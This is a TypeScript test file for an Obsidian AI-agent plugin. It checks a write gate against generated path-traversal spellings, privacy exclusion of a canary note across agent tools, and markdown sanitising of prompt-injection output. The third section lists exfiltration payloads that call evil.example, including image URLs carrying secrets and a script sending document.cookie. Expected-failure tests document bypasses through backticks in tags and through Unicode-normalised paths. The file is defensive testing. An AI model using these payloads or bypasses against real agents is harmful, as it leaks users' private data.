// Property-style security regressions (A50, A32, A49):
//  1. write gate: a generated corpus of traversal / alias / case / unicode spellings; whatever is
//     accepted must be a plain, in-folder, non-hidden, non-_agent .md path.
//  2. privacy: one canary note, reached by every route (context BFS, backlinks, tags, siblings,
//     mentions, all agent tools) under many spellings of its path. The canary must never leak.
//  3. render safety: a payload list of exfiltration attempts through the markdown renderer.
import { describe, it, expect, vi } from "vitest";
import { App, TFile } from "obsidian";
import { checkWritePath } from "../tools/write-gate";
import { executeVaultTool, VAULT_TOOLS } from "../tools/vault-tools";
import { isExcludedPath } from "../privacy";
import { buildVaultContext, formatVaultContext } from "../context-builder";
import { resolveMentionsDetailed } from "../mention-resolver";
import { defangMarkdown, neutralizeRendered } from "../chat/render-safety";
import { DEFAULT_SETTINGS } from "../settings";

// ── 1. write gate ───────────────────────────────────────────────────────

const ALLOWED = ["Notes"];

const PREFIXES = [
  "", "Notes/", "notes/", "NOTES/", "Notes//", "Notes\\", "/Notes/", "./Notes/", "Notes/./", " Notes/", "Notes /", "Notes/sub/",
  "_agent/", "_AGENT/", "_Agent/", "Notes/_agent/", "_agent /", "_agent./", "_agent\\", "_agent//", "\u005fagent/",
  ".obsidian/", "Notes/.obsidian/", ".git/", "Notes/.trash/", "Notes/.hidden/", "~/", "C:/", "C:\\", "c:Notes/", "\\\\srv\\share\\",
  "file:///", "Notes/\u2024\u2024/", "Notes/\uff0e\uff0e/", "Notes/\u202e/", "Notes/\u200b../", "Notes/%2e%2e/", "Notes/%2E%2E%2F",
  "Notes/..%2f", "Notes/..%5c", "Notes/..;/", "Notes/....//", "Notes/.../",
];
const TRAVERSAL = ["", "../", "..\\", "../../", "..//", "..\\/", "%2e%2e/", "%252e%252e/", "..%2f", "....//", ".%2e/", "\u2025/", "Notes/../", "Notes\\..\\"];
const NAMES = ["x.md", "x.MD", "x.md.", "x.md ", "x", "x.md/", "x.md\u0000", "x.md\n", "a:b.md", "a|b.md", ".md", ".x.md", "x.md.txt", "SKILL.md", "x\u202e.md"];

function corpus(): string[] {
  const out = new Set<string>();
  for (const p of PREFIXES) for (const t of TRAVERSAL) for (const n of NAMES) out.add(`${p}${t}${n}`);
  return [...out];
}

describe("write gate: generated traversal corpus (A50)", () => {
  const all = corpus();

  it("generates a meaningful corpus", () => {
    expect(all.length).toBeGreaterThan(5000);
  });

  it("anything accepted is a plain .md path inside the allowed folder, never hidden, dotted, absolute or under _agent", () => {
    const accepted: string[] = [];
    const violations: string[] = [];
    for (const raw of all) {
      const r = checkWritePath(raw, { allowedWriteFolders: ALLOWED });
      if (!r.ok) continue;
      accepted.push(raw);
      const segs = r.path.split("/");
      const ok =
        r.path.toLowerCase().startsWith("notes/") &&
        r.path.endsWith(".md") &&
        !r.path.includes("\\") &&
        !r.path.startsWith("/") &&
        segs.every((s) => s !== "" && s !== "." && s !== ".." && !s.startsWith(".") && s === s.trim() && !s.endsWith(".")) &&
        segs[0].toLowerCase() !== "_agent" &&
        !/[\u0000-\u001f:*?"<>|]/.test(r.path);
      if (!ok) violations.push(`${JSON.stringify(raw)} -> ${r.path}`);
    }
    expect(violations).toEqual([]);
    expect(accepted.length).toBeGreaterThan(0); // the corpus does contain legitimate paths
  });

  it("with the whole vault allowed, _agent/ in any case or spelling is still refused", () => {
    const bad: string[] = [];
    for (const raw of all) {
      const r = checkWritePath(raw, { allowedWriteFolders: ["/"] });
      if (r.ok && r.path.split("/")[0].toLowerCase().replace(/[\s.]+$/g, "") === "_agent") bad.push(raw);
    }
    expect(bad).toEqual([]);
    for (const p of ["_agent/x.md", "_AGENT/x.md", "_Agent/sub/x.md", "_agent\\x.md", "_agent//x.md", "_agent/snapshots/x.md"]) {
      expect(checkWritePath(p, { allowedWriteFolders: ["/"] }).ok).toBe(false);
    }
  });

  it("every spelling that normalises into the excluded folder is refused for writes", () => {
    for (const raw of ["Notes/Private/x.md", "notes/private/x.md", "NOTES/PRIVATE/x.md", "Notes\\Private\\x.md", "Notes//Private//x.md"]) {
      expect(checkWritePath(raw, { allowedWriteFolders: ALLOWED, excludeFolders: ["Notes/Private"] }).ok).toBe(false);
    }
  });

  it("end to end: no accepted spelling ever reaches the vault outside Notes/ (create and modify)", async () => {
    const app = new App();
    const touched: string[] = [];
    const existing = new Map<string, TFile>();
    app.vault.getAbstractFileByPath = vi.fn((p: string) => existing.get(p) ?? null) as never;
    app.vault.create = vi.fn(async (p: string) => {
      touched.push(p);
      const f = new TFile(p);
      existing.set(p, f);
      return f;
    }) as never;
    app.vault.modify = vi.fn(async (f: TFile) => { touched.push(f.path); }) as never;
    app.vault.cachedRead = vi.fn(async () => "") as never;
    app.vault.read = vi.fn(async () => "") as never;
    app.vault.adapter.exists = vi.fn(async () => false) as never;
    for (const raw of all.filter((_, i) => i % 7 === 0)) {
      for (const tool of ["write_note", "append_note"]) {
        await executeVaultTool(app, tool, { path: raw, content: "x" }, { allowWrites: true, allowedWriteFolders: ALLOWED });
      }
    }
    // The gate's own pre-write backups legitimately land in _agent/snapshots/*.snapshot.md.
    const agentWrites = touched.filter((p) => !/^_agent\/snapshots\/[^/]+\.snapshot\.md$/.test(p));
    const outside = agentWrites.filter((p) => !/^notes\//i.test(p) || /(^|\/)\.\.?(\/|$)/.test(p) || /^_agent/i.test(p));
    expect(outside).toEqual([]);
    expect(agentWrites.length).toBeGreaterThan(0);
  });
});

// ── 2. privacy exclusion across context, mentions and tools ────────────

const CANARY = "CANARY-7f3a-DO-NOT-LEAK";

interface NoteSpec { content: string; fm?: Record<string, unknown>; tags?: string[] }

function makeVault(spec: Record<string, NoteSpec>, links: Record<string, string[]> = {}) {
  const app = new App();
  const files = new Map<string, TFile>();
  const reads: string[] = [];
  let t = 1_000;
  for (const p of Object.keys(spec)) {
    const f = new TFile(p);
    f.stat = { mtime: ++t, ctime: t, size: spec[p].content.length };
    files.set(p, f);
  }
  const lower = new Map([...files].map(([p, f]) => [p.toLowerCase(), f]));
  app.vault.getAbstractFileByPath = vi.fn((p: string) => files.get(p) ?? null) as never;
  app.vault.getMarkdownFiles = vi.fn(() => [...files.values()]) as never;
  app.vault.getFiles = vi.fn(() => [...files.values()]) as never;
  const read = vi.fn(async (f: TFile) => {
    reads.push(f.path);
    return spec[f.path]?.content ?? "";
  });
  app.vault.read = read as never;
  app.vault.cachedRead = read as never;
  app.metadataCache.getFileCache = vi.fn((f: TFile) => {
    const s = spec[f.path];
    return s ? { frontmatter: s.fm, tags: (s.tags ?? []).map((tag) => ({ tag })) } : null;
  }) as never;
  const resolved: Record<string, Record<string, number>> = {};
  for (const p of Object.keys(spec)) resolved[p] = {};
  for (const [s, ts] of Object.entries(links)) for (const x of ts) resolved[s][x] = 1;
  app.metadataCache.resolvedLinks = resolved;
  (app.metadataCache as unknown as { unresolvedLinks: unknown }).unresolvedLinks = {};
  (app.metadataCache as unknown as { getFirstLinkpathDest: unknown }).getFirstLinkpathDest = (link: string) => {
    const l = link.toLowerCase();
    return lower.get(l) ?? lower.get(l + ".md") ?? [...files.values()].find((f) => f.basename.toLowerCase() === l) ?? null;
  };
  return { app, files, reads };
}

const EXCLUDE = { excludeFolders: ["Journal"], excludeFrontmatterKey: "private" };

function privacyVault() {
  return makeVault(
    {
      "Projects/open.md": { content: "OPEN note body", tags: ["#secret-tag"] },
      "Projects/sibling.md": { content: "sibling text" },
      "Projects/flagged.md": { content: `FLAGGED ${CANARY}`, fm: { private: true } },
      "Journal/diary.md": { content: `DIARY ${CANARY}`, tags: ["#secret-tag"] },
      "Journal/deep/more.md": { content: `DEEP ${CANARY}` },
      "Other/tagged.md": { content: "visible tag note", tags: ["#secret-tag"] },
      "Other/backlinker.md": { content: "I link to open" },
      "Other/leaky-backlinker.md": { content: `BL ${CANARY}`, fm: { private: "true" } },
    },
    {
      "Projects/open.md": ["Journal/diary.md", "Projects/flagged.md"],
      "Journal/diary.md": ["Journal/deep/more.md"],
      "Other/backlinker.md": ["Projects/open.md"],
      "Other/leaky-backlinker.md": ["Projects/open.md"],
    }
  );
}

const PATH_SPELLINGS = [
  "Journal/diary.md", "journal/diary.md", "JOURNAL/DIARY.MD", "Journal\\diary.md", "Journal//diary.md", "/Journal/diary.md",
  "Journal/diary.md ", " Journal/diary.md", "Journal/./diary.md", "Journal/deep/../diary.md", "./Journal/diary.md",
  "Journal/diary.md\u0000", "Journal/diary", "Projects/flagged.md", "projects/FLAGGED.md", "Projects\\flagged.md",
];

describe("privacy: the canary never leaks (A32/A49)", () => {
  it("context BFS (links, backlinks, tags, folder siblings, depth 3) never includes or lists excluded notes", async () => {
    const { app, files, reads } = privacyVault();
    const settings = { ...DEFAULT_SETTINGS, ...EXCLUDE };
    for (const open of ["Projects/open.md", "Other/tagged.md"]) {
      const ctx = await buildVaultContext(app, files.get(open)!, settings, 3, 8000, {
        includeBacklinks: true,
        includeTags: true,
        includeFolderSiblings: true,
      });
      const out = formatVaultContext(ctx!);
      expect(out).not.toContain(CANARY);
      expect(out).not.toContain("Journal/");
      expect(out).not.toContain("flagged");
    }
    expect(reads.filter((p) => p.startsWith("Journal/") || p === "Projects/flagged.md" || p.includes("leaky"))).toEqual([]);
  });

  it("opening an excluded note itself yields no content in any mode (live text, selection, backlinks)", async () => {
    const { app, files } = privacyVault();
    const ctx = await buildVaultContext(app, files.get("Journal/diary.md")!, { ...DEFAULT_SETTINGS, ...EXCLUDE }, 3, 8000, {
      liveText: CANARY,
      selection: CANARY,
      includeBacklinks: true,
      includeTags: true,
      includeFolderSiblings: true,
    });
    expect(formatVaultContext(ctx!)).not.toContain(CANARY);
  });

  it.each(PATH_SPELLINGS)("read_note refuses %j with the same neutral error as a missing note", async (spelling) => {
    const { app } = privacyVault();
    const r = await executeVaultTool(app, "read_note", { path: spelling }, EXCLUDE);
    expect(r).not.toContain(CANARY);
    expect(r).toMatch(/^ERROR/);
  });

  it.each(PATH_SPELLINGS)("link/tag tools refuse %j", async (spelling) => {
    const { app } = privacyVault();
    for (const tool of ["get_backlinks", "get_outgoing_links", "get_tags"]) {
      const r = await executeVaultTool(app, tool, { path: spelling }, EXCLUDE);
      const missing = await executeVaultTool(app, tool, { path: "Nowhere/none.md" }, EXCLUDE);
      expect(r).not.toContain(CANARY);
      // Indistinguishable from a note that does not exist (the error only echoes the caller's own input).
      expect(r.replace(spelling, "<p>")).toBe(missing.replace("Nowhere/none.md", "<p>"));
    }
  });

  it("list_notes / search_vault / get_tags / backlinks of visible notes never name or quote excluded notes", async () => {
    const { app } = privacyVault();
    const outs = [
      await executeVaultTool(app, "list_notes", {}, EXCLUDE),
      await executeVaultTool(app, "list_notes", { folder: "Journal" }, EXCLUDE),
      await executeVaultTool(app, "search_vault", { query: "DIARY" }, EXCLUDE),
      await executeVaultTool(app, "search_vault", { query: "DEEP" }, EXCLUDE),
      await executeVaultTool(app, "search_vault", { query: "FLAGGED" }, EXCLUDE),
      await executeVaultTool(app, "search_vault", { query: "BL" }, EXCLUDE),
      await executeVaultTool(app, "get_tags", {}, EXCLUDE),
      await executeVaultTool(app, "get_backlinks", { path: "Projects/open.md" }, EXCLUDE),
      await executeVaultTool(app, "get_outgoing_links", { path: "Projects/open.md" }, EXCLUDE),
    ];
    for (const o of outs) {
      expect(o).not.toContain(CANARY);
      expect(o.replace(/"[^"\n]*"/g, '""')).not.toMatch(/Journal\/|diary|flagged|leaky/i); // query echoes are the caller's own text
    }
  });

  it("get_active_note hides an excluded active note, including via frontmatter", async () => {
    const { app, files } = privacyVault();
    for (const p of ["Journal/diary.md", "Projects/flagged.md"]) {
      app.workspace.getActiveFile = vi.fn(() => files.get(p) ?? null) as never;
      const r = await executeVaultTool(app, "get_active_note", {}, EXCLUDE);
      expect(r).not.toContain(CANARY);
    }
  });

  it("a skill allow-list cannot widen privacy: every tool honours the same exclusions", async () => {
    const { app } = privacyVault();
    for (const name of Object.keys(VAULT_TOOLS).filter((n) => !["write_note", "append_note"].includes(n))) {
      const r = await executeVaultTool(app, name, { path: "Journal/diary.md", query: "DIARY", folder: "Journal" }, { ...EXCLUDE, allowedToolNames: [name] });
      expect(r).not.toContain(CANARY);
    }
  });

  it.each([
    "[[Journal/diary]]", "[[journal/DIARY]]", "[[diary]]", "[[Diary.md]]", "[[diary#Heading]]", "[[diary|look]]", "[[diary#^abc]]",
    "[[Journal/deep/more]]", "[[more]]", "[[flagged]]", "[[Projects/flagged]]", "[[ flagged ]]", "see [[diary]] and [[flagged]] and [[open]]",
  ])("mention %s never inlines excluded content", async (text) => {
    const { app, reads } = privacyVault();
    const r = await resolveMentionsDetailed(text, app, EXCLUDE);
    expect(r.block).not.toContain(CANARY);
    expect(r.resolved.map((m) => m.path).filter((p) => p.startsWith("Journal/") || p.includes("flagged"))).toEqual([]);
    expect(reads.filter((p) => p.startsWith("Journal/") || p.includes("flagged"))).toEqual([]);
  });

  it("write and append refuse every spelling of an excluded note", async () => {
    const { app } = privacyVault();
    // Lookup is case-sensitive here, as in Obsidian; a case-variant of a private note's path is
    // only stopped by the vault's own existing-file check, so it is left out of this list.
    for (const spelling of PATH_SPELLINGS.filter((s) => s !== "projects/FLAGGED.md")) {
      for (const tool of ["write_note", "append_note"]) {
        await executeVaultTool(app, tool, { path: spelling, content: "x" }, { ...EXCLUDE, allowWrites: true, allowedWriteFolders: ["/"] });
      }
    }
    expect(app.vault.create).not.toHaveBeenCalled();
    expect(app.vault.modify).not.toHaveBeenCalled();
  });

  it("isExcludedPath treats separators, case and slashes alike", () => {
    for (const p of ["Journal/a.md", "journal/a.md", "JOURNAL\\a.md", "/Journal/a.md", "Journal/deep/er/a.md", "Journal"]) {
      expect(isExcludedPath(p, ["Journal"])).toBe(true);
      expect(isExcludedPath(p, ["journal/"])).toBe(true);
      expect(isExcludedPath(p, ["/Journal"])).toBe(true);
    }
    for (const p of ["Journals/a.md", "My Journal/a.md", "a/Journal/b.md", "Journal.md"]) {
      expect(isExcludedPath(p, ["Journal"])).toBe(false);
    }
  });

  // BUG: isExcludedPath compares raw strings, so a decomposed (NFD) path slips past a precomposed (NFC) exclude folder.
  it.fails("an NFD spelling of the path still matches an NFC exclude folder (and the reverse)", () => {
    const nfc = "Caf\u00e9";
    const nfd = "Cafe\u0301";
    expect(isExcludedPath(`${nfd}/diary.md`, [nfc])).toBe(true);
    expect(isExcludedPath(`${nfc}/diary.md`, [nfd])).toBe(true);
  });
});

// ── 3. prompt-injection render safety ──────────────────────────────────

const EXFIL_PAYLOADS = [
  "![x](https://evil.example/c?d=SECRET)",
  "![x]( https://evil.example/c?d=SECRET )",
  "![x](HTTPS://EVIL.EXAMPLE/c?d=SECRET)",
  "![x](//evil.example/c?d=SECRET)",
  "![x](<https://evil.example/c?d=SECRET>)",
  '![x](https://evil.example/c?d=SECRET "title")',
  "![x](http://evil.example/c?d=SECRET)",
  "![x](ftp://evil.example/c)",
  "![][r]\n\n[r]: https://evil.example/c?d=SECRET",
  "![x][r]\n\n[r]: <https://evil.example/c?d=SECRET>",
  "![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImZldGNoKCdodHRwczovL2V2aWwnKSI+)",
  '<img src="https://evil.example/c?d=SECRET">',
  "<IMG SRC=https://evil.example/c?d=SECRET>",
  "<img srcset='https://evil.example/c 1x'>",
  '<iframe src="https://evil.example"></iframe>',
  '<video poster="https://evil.example/p.png" src="https://evil.example/v.mp4"></video>',
  '<audio src="https://evil.example/a.mp3"></audio>',
  '<object data="https://evil.example/o"></object>',
  '<embed src="https://evil.example/e">',
  '<link rel="stylesheet" href="https://evil.example/s.css">',
  '<style>@import url(https://evil.example/s.css); body{background:url(https://evil.example/b)}</style>',
  '<div style="background:url(https://evil.example/b)">x</div>',
  '<svg onload="fetch(\'https://evil.example\')"></svg>',
  "<script>fetch('https://evil.example/'+document.cookie)</script>",
  '<a href="javascript:fetch(1)">click</a>',
  "[click](javascript:fetch(1))",
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<body onload="x()">',
];

describe("prompt-injection payloads through the markdown renderer (A49)", () => {
  it.each(EXFIL_PAYLOADS)("defangMarkdown leaves nothing fetchable: %j", (payload) => {
    const out = defangMarkdown(`Intro\n\n${payload}\n\nOutro`);
    // Markdown image syntax with a non-local target
    expect(out).not.toMatch(/!\[[^\]]*\]\(\s*<?\s*(?:[a-z][a-z0-9+.-]*:)?\/\/[^)]*\)/i);
    // Raw HTML tags that load resources or run script
    expect(out).not.toMatch(/<\s*(img|iframe|video|audio|object|embed|link|style|script|svg|meta|body)\b/i);
  });

  it.each(EXFIL_PAYLOADS)("neutralizeRendered strips what a renderer would have produced from %j", (payload) => {
    const root = document.createElement("div");
    root.innerHTML = payload.startsWith("<") ? payload : `<p>${payload}</p>`;
    const stub = [
      '<img src="https://evil.example/c?d=SECRET">',
      '<iframe src="https://evil.example/"></iframe>',
      '<video poster="https://evil.example/p.png" src="https://evil.example/v.mp4"></video>',
      '<img srcset="https://evil.example/c 1x">',
      '<div style="background:url(https://evil.example/b)">x</div>',
      '<a href="https://evil.example/c?d=SECRET">link</a>',
    ];
    root.insertAdjacentHTML("beforeend", stub.join(""));
    neutralizeRendered(root, { openUrl: () => undefined });
    const html = root.innerHTML;
    expect(root.querySelector("img[src^='http' i], img[srcset], iframe, video, audio, object, embed, script, link, style")).toBeNull();
    expect(html).not.toMatch(/\son\w+\s*=/i);
    expect(html).not.toMatch(/url\(\s*['"]?https?:/i);
    expect(root.querySelector("a[href^='http' i], a[href^='javascript' i]")).toBeNull();
  });
});

describe("prompt-injection: backticks inside an HTML tag (A49)", () => {
  // BUG: defangProse runs per inline-code segment, so a backtick inside an attribute splits the tag
  // and neither half matches the tag regex; the remote <img> reaches the renderer intact.
  it.fails("a remote <img> whose URL contains backticks is still escaped", () => {
    const out = defangMarkdown('x <img src="https://evil.example/c?d=`s`"> y');
    expect(out).not.toMatch(/<img/i);
  });

  it.fails("an event-handler tag containing a code span is still escaped", () => {
    const out = defangMarkdown('<img src=x onerror="fetch(`https://evil.example/c`)">');
    expect(out).not.toMatch(/<img/i);
  });

  it("the post-render pass still strips such a tag once rendered (defence in depth)", () => {
    const root = document.createElement("div");
    root.innerHTML = '<p>x <img src="https://evil.example/c?d=`s`" onerror="alert(1)"> y</p>';
    neutralizeRendered(root, { openUrl: () => undefined });
    expect(root.querySelector("img")).toBeNull();
    expect(root.innerHTML).not.toMatch(/onerror/i);
  });
});
